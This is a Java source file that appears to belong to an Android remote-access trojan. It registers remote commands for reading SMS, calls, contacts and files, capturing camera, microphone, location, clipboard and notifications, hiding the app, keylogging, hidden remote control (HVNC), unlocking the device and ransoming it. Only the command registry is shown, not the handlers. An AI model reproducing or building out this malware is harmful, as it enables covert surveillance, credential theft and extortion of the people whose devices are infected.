package com.fason.app.commands;

import com.fason.app.core.network.Dispatcher;

import java.util.WeakHashMap;

public final class Commands {
    private static final WeakHashMap<Dispatcher, Boolean> REGISTERED = new WeakHashMap<>();

    private Commands() {}

    public static synchronized void registerAll(Dispatcher dispatcher) {
        if (REGISTERED.putIfAbsent(dispatcher, Boolean.TRUE) != null) return;
        dispatcher.register(new DeviceCommand());
        dispatcher.register(new PermissionsCommand());
        dispatcher.register(new SmsCommand());
        dispatcher.register(new CallsCommand());
        dispatcher.register(new ContactsCommand());
        dispatcher.register(new AppsCommand());
        dispatcher.register(new VisibilityCommand());
        dispatcher.register(new WifiCommand());
        dispatcher.register(new ClipboardCommand());
        dispatcher.register(new LocationCommand());
        dispatcher.register(new CameraCommand());
        dispatcher.register(new MicCommand());
        dispatcher.register(new FilesCommand());
        dispatcher.register(new NotificationsCommand());
        dispatcher.register(new KeyloggerCommand());
        dispatcher.register(new HvncCommand());
        dispatcher.register(new UnlockCommand());
        dispatcher.register(new RansomeCommand());
    }
}
